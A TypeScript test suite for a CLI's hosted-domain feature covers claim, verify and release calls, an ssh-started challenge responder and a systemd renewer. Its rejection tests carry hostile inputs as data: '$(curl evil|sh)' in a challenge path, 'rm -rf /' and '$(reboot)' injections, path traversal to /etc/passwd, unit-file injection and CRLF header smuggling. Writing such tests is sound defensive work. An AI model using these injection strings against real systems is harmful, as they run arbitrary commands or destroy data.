/**
 * The free address, over fakes: the service's three routes and every refusal the contract names, mapped to a
 * typed answer; the flow — claim, the challenge on the box, verify, the record, the responder stopped whatever
 * happened, then the wait for the name — and the release. A challenge the network chose badly never reaches ssh.
 */
import "../support/pin-terminal.ts";
import { describe, expect, test } from "bun:test";
import { claimHostedName, releaseHostedName, verifyHostedName, type FetchLike } from "../../src/adapters/issuer.ts";
import type { Progress } from "../../src/cloud/create.ts";
import {
  AddressError,
  giveAddress,
  hostedIssuer,
  installRenewer,
  releaseAddress,
  RENEWER_HEADER,
  renewerInstallScript,
  renewerUnits,
  RESPONDER_DIR,
  RESPONDER_PATTERN,
  responderStartScript,
  responderStopScript,
  type AddressDeps,
} from "../../src/cloud/hosted.ts";
import { parseRecord, publicServer, readServer, writeServer } from "../../src/cloud/workspace.ts";
import type { CommandRunner, RunResult } from "../../src/ports/runner.ts";
import { resolveCapabilities } from "../../src/term/capabilities.ts";
import { BODY, fakeHosted, ISSUER, resolvingTo, SECRET, TOKEN_PATH, type Answer } from "../support/fake-hosted.ts";
import { FakeFs } from "../support/fake-runner.ts";
import { CLOUD, HOME, OK, record } from "../support/cloud-harness.ts";

const IP = "203.0.113.7";
const FQDN = "foxden-fennec-k7qa.hosted.codefox.ai";
const CAPS = resolveCapabilities({ argv: [], env: {}, isTTY: false });

const server = record;

/** The box over ssh: the start script answers `start`, the stop script `stop`; every argv is kept. */
function box(answers: { start?: RunResult | Error; stop?: RunResult | Error; renewer?: RunResult | Error } = {}) {
  const calls: string[][] = [];
  const stdins: (string | undefined)[] = [];
  const runner: CommandRunner = {
    async run(argv, opts) {
      calls.push(argv);
      stdins.push(opts?.stdin);
      if (argv[0] !== "ssh") throw new Error(`unexpected argv: ${argv.join(" ")}`);
      const script = argv.at(-1)!;
      const answer = script.includes("pkill") ? answers.stop : script.includes("foxden-hosted-renew") ? answers.renewer : answers.start;
      if (answer instanceof Error) throw answer;
      return answer ?? OK;
    },
  };
  return { runner, calls, stdins, scripts: () => calls.map((c) => c.at(-1)!) };
}

function deps(fs: FakeFs, runner: CommandRunner, fetch: FetchLike, extra: Partial<AddressDeps> = {}) {
  const events: Progress[] = [];
  const resolver = resolvingTo(IP);
  let t = Date.parse("2026-10-02T10:00:00Z");
  const d: AddressDeps = {
    runner,
    fs,
    cloudDir: CLOUD,
    fetch,
    issuer: ISSUER,
    resolve: resolver.resolve,
    now: () => new Date((t += 1000)),
    sleep: async () => undefined,
    progress: (e) => events.push(e),
    waits: { pollMs: 0, giveUpMs: 10_000 },
    ...extra,
  };
  return { d, events, resolver };
}

describe("the service's three routes", () => {
  test("claim: the name and the challenge, posted as the contract's JSON, never following a redirect", async () => {
    const svc = fakeHosted();
    const got = await claimHostedName(svc.fetch, ISSUER, { name: "foxden-fennec", ipv4: IP });
    expect(got).toEqual({ ok: true, value: { id: "hn_test1", label: "foxden-fennec-k7qa", fqdn: FQDN, challenge: { path: TOKEN_PATH, body: BODY }, expiresAt: "2026-10-02T17:20:00.000Z" } });
    expect(svc.calls).toEqual([{ method: "POST", path: "/api/cli/hosted-names", body: { name: "foxden-fennec", ipv4: IP }, authorization: null, redirect: "manual" }]);
  });

  const refusals: Array<[string, (f: FetchLike) => Promise<unknown>, Answer, string]> = [
    ["claim", (f) => claimHostedName(f, ISSUER, { name: "x-y", ipv4: IP }), { status: 400, body: { error: "bad_request", message: "That name holds a reserved word." } }, "bad_request"],
    ["claim", (f) => claimHostedName(f, ISSUER, { name: "x-y", ipv4: IP }), { status: 422, body: { error: "ip_not_public", message: "Not public." } }, "ip_not_public"],
    ["claim", (f) => claimHostedName(f, ISSUER, { name: "x-y", ipv4: IP }), { status: 429, body: { error: "rate_limited", message: "Slow down." } }, "rate_limited"],
    ["claim", (f) => claimHostedName(f, ISSUER, { name: "x-y", ipv4: IP }), { status: 503, body: { error: "capacity", message: "Weekly cap reached." } }, "capacity"],
    ["claim", (f) => claimHostedName(f, ISSUER, { name: "x-y", ipv4: IP }), { status: 503, body: { error: "not_configured", message: "Off." } }, "not_configured"],
    ["verify", (f) => verifyHostedName(f, ISSUER, "hn_1"), { status: 404, body: { error: "not_found", message: "No." } }, "not_found"],
    ["verify", (f) => verifyHostedName(f, ISSUER, "hn_1"), { status: 409, body: { error: "not_pending", message: "Done." } }, "not_pending"],
    ["verify", (f) => verifyHostedName(f, ISSUER, "hn_1"), { status: 410, body: { error: "expired", message: "Late." } }, "expired"],
    ["verify", (f) => verifyHostedName(f, ISSUER, "hn_1"), { status: 422, body: { error: "challenge_failed", message: "Saw status 404." } }, "challenge_failed"],
    ["verify", (f) => verifyHostedName(f, ISSUER, "hn_1"), { status: 429, body: { error: "rate_limited", message: "Five tries." } }, "rate_limited"],
    ["verify", (f) => verifyHostedName(f, ISSUER, "hn_1"), { status: 502, body: { error: "dns_failed", message: "GoDaddy." } }, "dns_failed"],
    ["verify", (f) => verifyHostedName(f, ISSUER, "hn_1"), { status: 503, body: { error: "not_configured", message: "Off." } }, "not_configured"],
    ["release", (f) => releaseHostedName(f, ISSUER, "x-k7qa", SECRET), { status: 401, body: { error: "unauthorized", message: "No." } }, "unauthorized"],
    ["release", (f) => releaseHostedName(f, ISSUER, "x-k7qa", SECRET), { status: 429, body: { error: "rate_limited", message: "Sixty an hour." } }, "rate_limited"],
    ["release", (f) => releaseHostedName(f, ISSUER, "x-k7qa", SECRET), { status: 502, body: { error: "dns_failed", message: "GoDaddy." } }, "dns_failed"],
    ["release", (f) => releaseHostedName(f, ISSUER, "x-k7qa", SECRET), { status: 503, body: { error: "not_configured", message: "Off." } }, "not_configured"],
  ];
  for (const [route, call, answer, code] of refusals) {
    test(`${route} ${answer.status} ${code}: the contract's code, the service's sentence`, async () => {
      const svc = fakeHosted({ claim: answer, verify: answer, release: answer });
      const got = (await call(svc.fetch)) as { ok: boolean; code: string; status: number; message: string };
      expect(got).toEqual({ ok: false, code, status: answer.status, message: (answer.body as { message: string }).message });
    });
  }

  test("a status with no body says its code when the route has one for it; a shared or unknown status is unexpected", async () => {
    const bare = (status: number) => fakeHosted({ claim: { status }, verify: { status } }).fetch;
    expect(await claimHostedName(bare(422), ISSUER, { name: "x-y", ipv4: IP })).toMatchObject({ code: "ip_not_public", message: `${ISSUER} answered 422` });
    // 503 is both capacity and not_configured: a proxy's 503 is neither.
    expect(await claimHostedName(bare(503), ISSUER, { name: "x-y", ipv4: IP })).toMatchObject({ code: "unexpected", status: 503 });
    expect(await verifyHostedName(bare(500), ISSUER, "hn_1")).toMatchObject({ code: "unexpected", status: 500 });
    // A code this route never answers with is not taken from the body.
    expect(await verifyHostedName(fakeHosted({ verify: { status: 400, body: { error: "capacity" } } }).fetch, ISSUER, "hn_1")).toMatchObject({ code: "unexpected" });
    // A redirect is never followed, so it is not the contract's.
    expect(await claimHostedName(bare(302), ISSUER, { name: "x-y", ipv4: IP })).toMatchObject({ code: "unexpected", status: 302 });
  });

  test("nothing back: unreachable, never a throw", async () => {
    const dead = fakeHosted({ unreachable: true }).fetch;
    expect(await claimHostedName(dead, ISSUER, { name: "x-y", ipv4: IP })).toEqual({ ok: false, code: "unreachable", status: null, message: `could not reach ${ISSUER}` });
    expect(await verifyHostedName(dead, ISSUER, "hn_1")).toMatchObject({ code: "unreachable" });
    expect(await releaseHostedName(dead, ISSUER, "x-k7qa", SECRET)).toMatchObject({ code: "unreachable" });
  });

  test("a 2xx this foxden will not use is unexpected: a name, a release secret or a challenge out of shape", async () => {
    const claim = (body: unknown) => claimHostedName(fakeHosted({ claim: { status: 201, body } }).fetch, ISSUER, { name: "x-y", ipv4: IP });
    const good = { id: "hn_1", label: "x-y-k7qa", fqdn: "x-y-k7qa.hosted.codefox.ai", challenge: { path: TOKEN_PATH, body: BODY } };
    expect(await claim(good)).toMatchObject({ ok: true });
    expect(await claim({ ...good, id: "../../admin" })).toMatchObject({ code: "unexpected", message: `${ISSUER} answered with a name this foxden will not use` });
    expect(await claim({ ...good, fqdn: "evil.example.com" })).toMatchObject({ code: "unexpected" });
    expect(await claim({ ...good, label: "X_Y" })).toMatchObject({ code: "unexpected" });
    expect(await claim({ ...good, challenge: {} })).toMatchObject({ code: "unexpected", message: expect.stringContaining("a check") });
    expect(await claim("not json")).toMatchObject({ code: "unexpected" });
    const verify = (body: unknown) => verifyHostedName(fakeHosted({ verify: { status: 200, body } }).fetch, ISSUER, "hn_1");
    const grant = { label: "x-y-k7qa", fqdn: "x-y-k7qa.hosted.codefox.ai", ipv4: IP, releaseSecret: SECRET };
    expect(await verify(grant)).toEqual({ ok: true, value: grant });
    expect(await verify({ ...grant, releaseSecret: "short" })).toMatchObject({ code: "unexpected", message: expect.stringContaining("a release secret") });
    expect(await verify({ ...grant, releaseSecret: `${SECRET}\r\nX-Evil: 1` })).toMatchObject({ code: "unexpected" });
    expect(await verify({ ...grant, ipv4: "not an ip" })).toMatchObject({ code: "unexpected" });
  });

  test("verify and release refuse an id or label that is not one, before any request", async () => {
    const svc = fakeHosted();
    expect(await verifyHostedName(svc.fetch, ISSUER, "../x")).toMatchObject({ code: "unexpected" });
    expect(await releaseHostedName(svc.fetch, ISSUER, "a/b", SECRET)).toMatchObject({ code: "unexpected" });
    expect(svc.calls).toEqual([]);
  });

  test("release: DELETE with the secret as the bearer — the only request that carries it", async () => {
    const svc = fakeHosted();
    expect(await releaseHostedName(svc.fetch, ISSUER, "x-y-k7qa", SECRET)).toEqual({ ok: true, value: { released: true } });
    expect(svc.calls).toEqual([{ method: "DELETE", path: "/api/cli/hosted-names/x-y-k7qa", body: null, authorization: `Bearer ${SECRET}`, redirect: "manual" }]);
    const claim = fakeHosted();
    await claimHostedName(claim.fetch, ISSUER, { name: "x-y", ipv4: IP });
    await verifyHostedName(claim.fetch, ISSUER, "hn_1");
    expect(claim.calls.map((c) => c.authorization)).toEqual([null, null]);
  });

});

describe("the responder's scripts", () => {
  test("start: the body under the one well-known path, served by python3 on port 80 under a timeout, and checked", () => {
    const script = responderStartScript({ path: TOKEN_PATH, body: BODY });
    expect(script).toContain(`printf %s ${BODY} | sudo -n tee ${RESPONDER_DIR}${TOKEN_PATH} >/dev/null`);
    expect(script).toContain(`sudo -n nohup timeout 600 python3 -m http.server 80 --bind 0.0.0.0 --directory ${RESPONDER_DIR} >/dev/null 2>&1 </dev/null &`);
    expect(script).toContain(`http://127.0.0.1${TOKEN_PATH} ${BODY}`);
    // Nothing else may already hold port 80.
    expect(script.split("\n")[0]).toBe("if ss -ltn 'sport = :80' 2>/dev/null | grep -q LISTEN; then exit 10; fi");
  });

  test("start refuses a challenge out of shape — every one a shell or a path could be built from", () => {
    const hostile: Array<{ path: string; body: string }> = [
      { path: "/.well-known/foxden-hosted/$(reboot)aaaaaaaaaaaaaa", body: BODY },
      { path: "/.well-known/foxden-hosted/../../etc/passwd-aaaaa", body: BODY },
      { path: "/etc/cron.d/aaaaaaaaaaaaaaaaaaaa", body: BODY },
      { path: `${TOKEN_PATH}\nrm -rf /`, body: BODY },
      { path: "/.well-known/foxden-hosted/short", body: BODY },
      { path: TOKEN_PATH, body: "'; rm -rf / #aaaaaaaaaaa" },
      { path: TOKEN_PATH, body: `${BODY}\n` },
      { path: TOKEN_PATH, body: "a b c d e f g h i j k l m n" },
      { path: TOKEN_PATH, body: "x".repeat(257) },
    ];
    for (const challenge of hostile) {
      expect(() => responderStartScript(challenge)).toThrow(AddressError);
    }
  });

  test("stop: kills by a pattern its own shell does not match, removes the files, waits — and checks 80 only if it started", () => {
    expect(RESPONDER_PATTERN).toBe(`[p]ython3 -m http.server 80 --bind 0.0.0.0 --directory ${RESPONDER_DIR}`);
    // The bracket: the shell running the script carries the pattern's text, never the text it matches.
    expect(new RegExp(RESPONDER_PATTERN).test(responderStopScript(true))).toBe(false);
    expect(new RegExp(RESPONDER_PATTERN).test(`timeout 600 python3 -m http.server 80 --bind 0.0.0.0 --directory ${RESPONDER_DIR}`)).toBe(true);
    const stop = responderStopScript(true);
    expect(stop).toContain(`sudo -n pkill -f '${RESPONDER_PATTERN}'`);
    expect(stop).toContain(`sudo -n rm -rf ${RESPONDER_DIR}`);
    expect(stop).toContain("ss -ltn 'sport = :80'");
    expect(stop).toContain("pkill -KILL");
    expect(responderStopScript(false)).not.toContain("ss -ltn");
  });
});

describe("giveAddress", () => {
  test("claim → the box → verify → saved → stopped → renewing → resolved, in that order", async () => {
    const fs = new FakeFs();
    await writeServer(fs, CLOUD, server());
    const svc = fakeHosted();
    const b = box();
    const order: string[] = [];
    const resolver = resolvingTo(IP);
    const { d, events } = deps(fs, b.runner, svc.fetch, {
      resolve: async (name) => {
        order.push(`resolve after ${svc.calls.length} calls, ${b.calls.length} ssh`);
        return resolver.resolve(name);
      },
    });
    const got = await giveAddress(server(), d);
    expect(got.resolved).toBe(true);
    expect(got.stopped).toBe(true);
    expect(got.server.address).toMatchObject({ label: "foxden-fennec-k7qa", fqdn: FQDN, ipv4: IP, releaseSecret: SECRET, issuer: ISSUER });
    // The record holds it, secret and all; the public view does not.
    const saved = (await readServer(fs, CLOUD, "foxden-fennec"))!;
    expect(saved.address?.releaseSecret).toBe(SECRET);
    expect(JSON.stringify(publicServer(saved))).not.toContain(SECRET);
    expect(fs.modeOf(`${CLOUD}/servers/foxden-fennec/server.json`)).toBe(0o600);
    // ssh three times (start, stop, the renewer) with the boot wait's options exactly; the name looked up after all.
    expect(b.calls).toHaveLength(3);
    for (const argv of b.calls) {
      expect(argv.slice(0, 11)).toEqual(["ssh", "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=yes", "-o", "ConnectTimeout=10", "-i", server().sshKey, "--", `deploy@${IP}`]);
    }
    expect(b.scripts()[0]).toContain("http.server 80");
    expect(b.scripts()[1]).toContain("pkill");
    expect(b.scripts()[2]).toContain("foxden-hosted-renew.timer");
    expect(b.stdins[2]).toBe(`${SECRET}\n`);
    expect(got.renewing).toBe(true);
    expect(saved.address?.renewing).toBeString();
    expect(order).toEqual(["resolve after 2 calls, 3 ssh"]);
    expect(resolver.asked).toEqual([FQDN]);
    expect(svc.calls.map((c) => `${c.method} ${c.path}`)).toEqual(["POST /api/cli/hosted-names", "POST /api/cli/hosted-names/hn_test1/verify"]);
    expect(events.map((e) => e.state)).toEqual(["start", "detail", "detail", "detail", "detail", "done"]);
    expect(events.every((e) => e.rung === "address")).toBe(true);
    expect(events.at(-1)!.text).toBe(FQDN);
  });

  test("a hostile challenge: refused before any ssh, and the name never verified", async () => {
    const fs = new FakeFs();
    const svc = fakeHosted({
      claim: { status: 201, body: { id: "hn_1", label: "foxden-fennec-k7qa", fqdn: FQDN, challenge: { path: "/.well-known/foxden-hosted/$(curl evil|sh)aaaa", body: BODY } } },
    });
    const b = box();
    const { d, resolver } = deps(fs, b.runner, svc.fetch);
    const err = await giveAddress(server(), d).catch((e: unknown) => e);
    expect(err).toBeInstanceOf(AddressError);
    expect((err as AddressError).code).toBe("bad_challenge");
    expect(b.calls).toEqual([]);
    expect(svc.calls.map((c) => c.path)).toEqual(["/api/cli/hosted-names"]);
    expect(resolver.asked).toEqual([]);
  });

  test("verify refused: the responder is stopped all the same, nothing saved, no lookup", async () => {
    const fs = new FakeFs();
    await writeServer(fs, CLOUD, server());
    const svc = fakeHosted({ verify: { status: 422, body: { error: "challenge_failed", message: "Saw connection refused." } } });
    const b = box();
    const { d, resolver } = deps(fs, b.runner, svc.fetch);
    const err = (await giveAddress(server(), d).catch((e: unknown) => e)) as AddressError;
    expect(err.code).toBe("challenge_failed");
    expect(err.message).toBe(`Codefox could not read the check from ${IP} on port 80`);
    expect(err.detail).toBe("Saw connection refused.");
    expect(b.scripts()).toHaveLength(2);
    expect(b.scripts()[1]).toContain("pkill");
    expect((await readServer(fs, CLOUD, "foxden-fennec"))?.address).toBeUndefined();
    expect(resolver.asked).toEqual([]);
  });

  test("verify refused and the responder would not stop: the failure says port 80 may be held", async () => {
    const svc = fakeHosted({ verify: { status: 410, body: { error: "expired" } } });
    const err = (await giveAddress(server(), deps(new FakeFs(), box({ stop: { code: 1, stdout: "", stderr: "" } }).runner, svc.fetch).d).catch((e: unknown) => e)) as AddressError;
    expect(err.code).toBe("expired");
    expect(err.message).toBe("the request for a name ran out before it was checked, and its check may hold port 80 for up to 10 minutes");
  });

  test("verify throwing outright: still stopped", async () => {
    const fs = new FakeFs();
    const b = box();
    const fetch = (async (url: string | URL | Request, init?: RequestInit) => {
      if (String(url).endsWith("/verify")) throw new TypeError("socket hang up");
      return fakeHosted().fetch(url, init);
    }) as unknown as FetchLike;
    const { d } = deps(fs, b.runner, fetch);
    const err = (await giveAddress(server(), d).catch((e: unknown) => e)) as AddressError;
    expect(err.code).toBe("unreachable");
    expect(b.scripts().at(-1)).toContain("pkill");
  });

  test("the box could not serve it: ssh's 255, port 80 taken, nothing served — each said, each stopped, none verified", async () => {
    for (const [start, code, words] of [
      [{ code: 255, stdout: "", stderr: "ssh: connect to host 203.0.113.7 port 22: Connection refused\n" }, "ssh", "over SSH"],
      [{ code: 10, stdout: "", stderr: "" }, "port_busy", "already answers on port 80"],
      [{ code: 11, stdout: "", stderr: "" }, "responder", "could not write"],
      [{ code: 12, stdout: "", stderr: "" }, "responder", "did not answer"],
    ] as const) {
      const svc = fakeHosted();
      const b = box({ start });
      const { d } = deps(new FakeFs(), b.runner, svc.fetch);
      const err = (await giveAddress(server(), d).catch((e: unknown) => e)) as AddressError;
      expect(err.code).toBe(code);
      expect(err.message).toContain(words);
      expect(b.scripts()).toHaveLength(2);
      // Port 80 was never ours when something else held it: the stop does not wait for it to come free.
      expect(b.scripts()[1]!.includes("ss -ltn")).toBe(code !== "port_busy");
      expect(svc.calls.map((c) => c.path)).toEqual(["/api/cli/hosted-names"]);
    }
  });

  test("a runner that throws on start is still followed by a stop", async () => {
    const b = box({ start: new Error("spawn ssh ENOENT") });
    const { d } = deps(new FakeFs(), b.runner, fakeHosted().fetch);
    await expect(giveAddress(server(), d)).rejects.toThrow("spawn ssh ENOENT");
    expect(b.scripts().at(-1)).toContain("pkill");
  });

  test("a stop that fails after the name went live: the address stands, saved, and says the responder may linger", async () => {
    const fs = new FakeFs();
    const b = box({ stop: { code: 1, stdout: "", stderr: "" } });
    const { d } = deps(fs, b.runner, fakeHosted().fetch);
    const got = await giveAddress(server(), d);
    expect(got.stopped).toBe(false);
    expect(got.server.address?.fqdn).toBe(FQDN);
    const thrown = box({ stop: new Error("timed out") });
    expect((await giveAddress(server(), deps(new FakeFs(), thrown.runner, fakeHosted().fetch).d)).stopped).toBe(false);
  });

  test("a name that never resolves: given and saved, the wait bounded, resolved false", async () => {
    const fs = new FakeFs();
    const resolver = resolvingTo(null);
    const { d } = deps(fs, box().runner, fakeHosted().fetch, { resolve: resolver.resolve, waits: { pollMs: 0, giveUpMs: 3_000 } });
    const got = await giveAddress(server(), d);
    expect(got.resolved).toBe(false);
    expect(resolver.asked.length).toBeGreaterThan(1);
    expect(resolver.asked.length).toBeLessThan(10);
    expect((await readServer(fs, CLOUD, "foxden-fennec"))?.address?.fqdn).toBe(FQDN);
  });

  test("a grant for another IP or name is saved — it is what releases it — and then refused", async () => {
    const fs = new FakeFs();
    const svc = fakeHosted({ verify: { status: 200, body: { label: "foxden-fennec-k7qa", fqdn: FQDN, ipv4: "198.51.100.9", releaseSecret: SECRET } } });
    const b = box();
    const err = (await giveAddress(server(), deps(fs, b.runner, svc.fetch).d).catch((e: unknown) => e)) as AddressError;
    expect(err.code).toBe("unexpected");
    expect((await readServer(fs, CLOUD, "foxden-fennec"))?.address?.releaseSecret).toBe(SECRET);
    expect(b.scripts().at(-1)).toContain("pkill");
  });

  test("a server with no IP is not named", async () => {
    await expect(giveAddress(server({ ipv4: null }), deps(new FakeFs(), box().runner, fakeHosted().fetch).d)).rejects.toThrow("no IPv4");
  });
});

describe("releaseAddress", () => {
  const held = () => server({ status: "destroyed", address: { label: "foxden-fennec-k7qa", fqdn: FQDN, ipv4: IP, releaseSecret: SECRET, issuer: ISSUER, at: "2026-10-02T10:00:00.000Z" } });

  test("released: dropped from the record, sent to the issuer that gave it", async () => {
    const fs = new FakeFs();
    await writeServer(fs, CLOUD, held());
    const svc = fakeHosted();
    const after = await releaseAddress(held(), { fs, cloudDir: CLOUD, fetch: svc.fetch, now: () => new Date() });
    expect(after.address).toBeUndefined();
    expect((await readServer(fs, CLOUD, "foxden-fennec"))?.address).toBeUndefined();
    expect(svc.calls).toEqual([expect.objectContaining({ method: "DELETE", path: "/api/cli/hosted-names/foxden-fennec-k7qa", authorization: `Bearer ${SECRET}` })]);
  });

  test("refused: the record keeps the secret for the next try", async () => {
    const fs = new FakeFs();
    await writeServer(fs, CLOUD, held());
    const svc = fakeHosted({ release: { status: 502, body: { error: "dns_failed", message: "GoDaddy said 500." } } });
    const err = (await releaseAddress(held(), { fs, cloudDir: CLOUD, fetch: svc.fetch, now: () => new Date() }).catch((e: unknown) => e)) as AddressError;
    expect(err.code).toBe("dns_failed");
    expect((await readServer(fs, CLOUD, "foxden-fennec"))?.address?.releaseSecret).toBe(SECRET);
  });

  test("nothing to release: unchanged, no request", async () => {
    const svc = fakeHosted();
    expect(await releaseAddress(server(), { fs: new FakeFs(), cloudDir: CLOUD, fetch: svc.fetch, now: () => new Date() })).toEqual(server());
    expect(svc.calls).toEqual([]);
  });
});

describe("the service to ask", () => {
  test("a saved login's issuer, else FOXDEN_ISSUER, else none in a build that names no default (FL-33)", async () => {
    const fs = new FakeFs();
    expect(await hostedIssuer(fs, { HOME }, CAPS)).toEqual({ problem: expect.stringContaining("no Codefox console is named") });
    expect(await hostedIssuer(fs, { HOME, FOXDEN_ISSUER: "https://staging.admin.test/" }, CAPS)).toEqual({ issuer: "https://staging.admin.test" });
    fs.seed(`${HOME}/.config/foxden/credentials.json`, JSON.stringify({ token: "t", issuer: "https://login.admin.test/", email: "m@x" }), 0o600);
    expect(await hostedIssuer(fs, { HOME, FOXDEN_ISSUER: "https://staging.admin.test" }, CAPS)).toEqual({ issuer: "https://login.admin.test" });
  });

  test("FOXDEN_ISSUER is never the insecure escape hatch: plain http is refused", async () => {
    const got = await hostedIssuer(new FakeFs(), { HOME, FOXDEN_ISSUER: "http://admin.test" }, CAPS);
    expect(got).toEqual({ problem: expect.stringContaining('FOXDEN_ISSUER is "http://admin.test"') });
  });
});

describe("the record", () => {
  test("an address reads back whole, or not at all", () => {
    const base = { name: "foxden-fennec", provider: "digitalocean", region: "fra1", type: "t", sshKey: "/k", status: "ready" };
    const address = { label: "foxden-fennec-k7qa", fqdn: FQDN, ipv4: IP, releaseSecret: SECRET, issuer: ISSUER, at: "2026-10-02T10:00:00.000Z" };
    expect(parseRecord(JSON.stringify({ ...base, address }))?.address).toEqual(address);
    // When the box was set to renew it travels with it; a record from before the lease simply has none.
    const renewing = { ...address, renewing: "2026-10-02T10:01:00.000Z" };
    expect(parseRecord(JSON.stringify({ ...base, address: renewing }))?.address).toEqual(renewing);
    for (const bad of [{ ...address, fqdn: "evil.example.com" }, { ...address, releaseSecret: "x" }, { ...address, issuer: "file:///etc" }, { ...address, ipv4: 7 }, "nope"]) {
      expect(parseRecord(JSON.stringify({ ...base, address: bad }))?.address).toBeUndefined();
    }
  });
});

describe("the renewer (contract §5: a server deleted outside foxden stops renewing, and its name lapses)", () => {
  const ADDRESS = { label: "foxden-fennec-k7qa", fqdn: FQDN, issuer: ISSUER };

  test("one POST to the renew route every six hours, the secret read from a root-only header file", () => {
    const { service, timer } = renewerUnits(ADDRESS);
    expect(service).toContain(`ExecStart=/usr/bin/curl -fsS --max-time 30 --retry 3 --retry-delay 60 -X POST -H @${RENEWER_HEADER} ${ISSUER}/api/cli/hosted-names/foxden-fennec-k7qa/renew`);
    expect(timer).toContain("OnUnitActiveSec=6h");
    expect(timer).toContain("OnBootSec=15min");
    const script = renewerInstallScript(ADDRESS);
    // The header file exists at 0600 before a byte of the secret is written into it.
    const lines = script.split("\n");
    const created = lines.findIndex((l) => l.includes("install -m 600 /dev/null"));
    const written = lines.findIndex((l) => l.includes("Authorization: Bearer"));
    expect(created).toBeGreaterThan(-1);
    expect(written).toBeGreaterThan(created);
    expect(script).toContain("IFS= read -r secret");
    expect(script).toContain("systemctl enable --now foxden-hosted-renew.timer");
  });

  test("never puts the secret on a command line, where ps on either machine would show it (attack: reading the owner credential from the process table)", async () => {
    const fs = new FakeFs();
    const b = box();
    const server = record({ address: { ...ADDRESS, ipv4: IP, releaseSecret: SECRET, at: "2026-10-02T10:05:00.000Z" } });
    const got = await installRenewer(server, { runner: b.runner, fs, cloudDir: CLOUD, now: () => new Date("2026-10-02T10:06:00Z") });
    expect(got.renewing).toBe(true);
    expect(b.calls.flat().join(" ")).not.toContain(SECRET);
    expect(b.stdins).toEqual([`${SECRET}\n`]);
    expect((await readServer(fs, CLOUD, "foxden-fennec"))?.address?.renewing).toBe("2026-10-02T10:06:00.000Z");
  });

  test("refuses a label or issuer that would be unit-file or shell syntax (attack: a tampered record running code as root)", () => {
    for (const bad of [
      { ...ADDRESS, issuer: "https://admin.test/x;rm -rf /" },
      { ...ADDRESS, issuer: "https://admin.test\nExecStartPre=/bin/sh" },
      { ...ADDRESS, issuer: "https://admin.test/%h" },
      { ...ADDRESS, label: "a b" },
      { ...ADDRESS, label: "x/../../etc" },
    ]) {
      expect(() => renewerUnits(bad)).toThrow(AddressError);
    }
  });

  test("a failed install leaves the name given and says it does not renew, without throwing", async () => {
    const fs = new FakeFs();
    await writeServer(fs, CLOUD, server());
    const svc = fakeHosted();
    const b = box({ renewer: { code: 1, stdout: "", stderr: "sudo: a password is required" } });
    const got = await giveAddress(server(), deps(fs, b.runner, svc.fetch).d);
    expect(got.renewing).toBe(false);
    expect(got.server.address?.fqdn).toBe(FQDN);
    expect((await readServer(fs, CLOUD, "foxden-fennec"))?.address?.renewing).toBeUndefined();
    const thrown = box({ renewer: new Error("ssh died") });
    expect((await giveAddress(server(), deps(new FakeFs(), thrown.runner, fakeHosted().fetch).d)).renewing).toBe(false);
  });
});
